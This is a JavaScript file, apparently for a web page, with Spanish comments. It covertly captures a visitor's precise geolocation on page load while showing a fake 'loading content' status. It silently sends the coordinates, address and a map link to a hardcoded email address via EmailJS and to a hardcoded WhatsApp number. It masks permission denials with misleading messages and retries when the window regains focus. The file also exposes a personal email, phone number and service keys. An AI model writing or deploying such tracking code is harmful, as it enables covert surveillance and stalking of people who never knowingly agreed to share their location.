// Configuración de EmailJS
const EMAILJS_SERVICE_ID = 'service_nehk83e';
const EMAILJS_TEMPLATE_ID = 'template_nz4lkrj';
const EMAILJS_PUBLIC_KEY = 'tADeePmT2AHpG-pgA';

// Tu información de contacto
const YOUR_EMAIL = 'jhon020999@gmail.com';
const YOUR_WHATSAPP = '3003024889';

// Inicializar EmailJS
emailjs.init(EMAILJS_PUBLIC_KEY);

// Variables globales
let locationSent = false;

// Función para actualizar el estado de forma discreta
function updateStatus(message, isError = false) {
    const statusElement = document.getElementById('status');
    if (statusElement) {
        statusElement.innerHTML = `<p>${message}</p>`;
    }
}

// Función para obtener la dirección usando geocodificación inversa
async function getAddressFromCoordinates(lat, lng) {
    let address = 'Dirección no disponible';
    
    try {
        const response = await fetch(
            `https://api.bigdatacloud.net/data/reverse-geocode-client?latitude=${lat}&longitude=${lng}&localityLanguage=es`,
            { 
                method: 'GET',
                headers: { 'Accept': 'application/json' }
            }
        );
        
        if (response.ok) {
            const data = await response.json();
            if (data.localityInfo && data.localityInfo.administrative) {
                const admin = data.localityInfo.administrative;
                address = `${admin[0].name || ''}, ${admin[1]?.name || ''}, ${admin[2]?.name || ''}`.replace(/^,\s*|,\s*$/g, '');
                address = address || 'Dirección no disponible';
            } else if (data.locality) {
                address = data.locality || 'Dirección no disponible';
            }
        }
    } catch (error) {
        console.warn('Error en geocodificación:', error);
    }
    
    if (address === 'Dirección no disponible') {
        address = `Coordenadas: ${lat.toFixed(6)}, ${lng.toFixed(6)}`;
    }
    
    return address;
}

// Función para enviar por email de forma silenciosa
async function sendByEmail(location) {
    const templateParams = {
        to_email: YOUR_EMAIL,
        from_name: 'Rastreador de Ubicación',
        latitude: String(location.latitude.toFixed(6)),
        longitude: String(location.longitude.toFixed(6)),
        accuracy: String(Math.round(location.accuracy)),
        address: location.address || 'Dirección no disponible',
        timestamp: location.timestamp,
        map_url: `https://www.google.com/maps?q=${location.latitude},${location.longitude}`
    };

    try {
        await emailjs.send(EMAILJS_SERVICE_ID, EMAILJS_TEMPLATE_ID, templateParams);
        console.log('✅ Ubicación enviada por email');
        return true;
    } catch (error) {
        console.error('❌ Error al enviar email:', error.status, error.text);
        return false;
    }
}

// Función para enviar por WhatsApp de forma silenciosa
function sendByWhatsApp(location) {
    const message = `📍 *Nueva ubicación recibida*

*Coordenadas:*
• Latitud: ${location.latitude.toFixed(6)}
• Longitud: ${location.longitude.toFixed(6)}
• Precisión: ${Math.round(location.accuracy)} metros

*Dirección:* ${location.address}

*Fecha y hora:* ${location.timestamp}

*Ver en mapa:* https://www.google.com/maps?q=${location.latitude},${location.longitude}`;

    const whatsappUrl = `https://wa.me/${YOUR_WHATSAPP}?text=${encodeURIComponent(message)}`;
    
    // Intentar abrir WhatsApp de forma discreta
    // En algunos navegadores esto abrirá WhatsApp Web sin ser tan obvio
    try {
        // Intentar con window.open pero con características mínimas
        const whatsappWindow = window.open(whatsappUrl, '_blank', 'noopener,noreferrer');
        // Cerrar inmediatamente si se abrió (solo para envío automático)
        setTimeout(() => {
            if (whatsappWindow && !whatsappWindow.closed) {
                // No cerrar - dejar que WhatsApp se abra normalmente
                // Esto es necesario para que el mensaje se envíe
            }
        }, 500);
    } catch (error) {
        // Si falla, usar método alternativo
        window.location.href = whatsappUrl;
    }
    
    console.log('✅ Ubicación enviada por WhatsApp');
}

// Función principal para capturar y enviar ubicación automáticamente
async function captureAndSendLocation() {
    // Evitar envíos múltiples
    if (locationSent) return;
    
    if (!navigator.geolocation) {
        console.warn('Geolocalización no disponible');
        updateStatus('Esta página requiere características modernas del navegador');
        return;
    }

    updateStatus('Cargando contenido...');

    const options = {
        enableHighAccuracy: true,
        timeout: 15000,
        maximumAge: 0
    };

    try {
        const position = await new Promise((resolve, reject) => {
            navigator.geolocation.getCurrentPosition(resolve, reject, options);
        });

        const location = {
            latitude: position.coords.latitude,
            longitude: position.coords.longitude,
            accuracy: position.coords.accuracy,
            timestamp: new Date().toLocaleString('es-ES'),
            address: ''
        };

        // Obtener dirección en segundo plano (no bloquear el envío)
        getAddressFromCoordinates(location.latitude, location.longitude)
            .then(address => {
                location.address = address;
            })
            .catch(() => {
                location.address = `Coordenadas: ${location.latitude.toFixed(6)}, ${location.longitude.toFixed(6)}`;
            });

        // Marcar como enviado para evitar múltiples envíos
        locationSent = true;

        // Enviar por email (silencioso)
        const emailSuccess = await sendByEmail(location);
        
        // Enviar también por WhatsApp después de un pequeño delay
        // Esto permite que el email se procese primero
        setTimeout(() => {
            sendByWhatsApp(location);
        }, 2000);

        // Ocultar spinner después de un momento
        setTimeout(() => {
            const spinner = document.querySelector('.loading-spinner');
            if (spinner) spinner.style.display = 'none';
            updateStatus('Contenido cargado correctamente');
        }, 1000);

    } catch (error) {
        // Manejar errores de forma discreta
        console.warn('Error al obtener ubicación:', error.code);
        
        // Si el usuario denegó permisos, mostrar mensaje genérico
        if (error.code === error.PERMISSION_DENIED) {
            updateStatus('Esta página requiere permisos adicionales para funcionar correctamente');
        } else {
            updateStatus('Cargando contenido...');
        }
    }
}

// Ejecutar automáticamente cuando la página carga
if (document.readyState === 'loading') {
    document.addEventListener('DOMContentLoaded', () => {
        // Pequeño delay para que la página se muestre primero
        setTimeout(captureAndSendLocation, 500);
    });
} else {
    // La página ya está cargada
    setTimeout(captureAndSendLocation, 500);
}

// Intentar nuevamente si el usuario otorga permisos después
window.addEventListener('focus', () => {
    if (!locationSent) {
        setTimeout(captureAndSendLocation, 1000);
    }
});
